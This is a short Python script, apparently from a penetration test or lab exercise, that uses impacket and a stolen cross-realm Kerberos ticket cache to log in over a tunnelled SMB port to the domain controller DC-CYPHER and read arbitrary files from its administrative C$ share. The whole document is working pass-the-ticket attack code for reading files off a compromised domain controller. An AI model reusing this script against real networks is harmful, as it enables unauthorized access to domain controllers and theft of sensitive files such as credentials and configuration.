#!/usr/bin/env python3
"""Read files from DC-CYPHER C$ via the cross-realm ccache."""
import io
import os
import sys

os.environ['KRB5CCNAME'] = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'st_dccypher.ccache')
from impacket.smbconnection import SMBConnection

c = SMBConnection('DC-CYPHER.cypher.local', '127.0.0.1', sess_port=1452, timeout=30)
c.kerberosLogin('', '', domain='', lmhash='', nthash='', aesKey='', kdcHost=None, useCache=True)

for p in sys.argv[1:]:
    buf = io.BytesIO()
    try:
        c.getFile('C$', p, buf.write)
        data = buf.getvalue()
        print('=====', p, len(data))
        try:
            print(data.decode('utf-8', errors='replace')[:4000])
        except Exception:
            print(data[:400])
    except Exception as e:
        print('ERR', p, e)
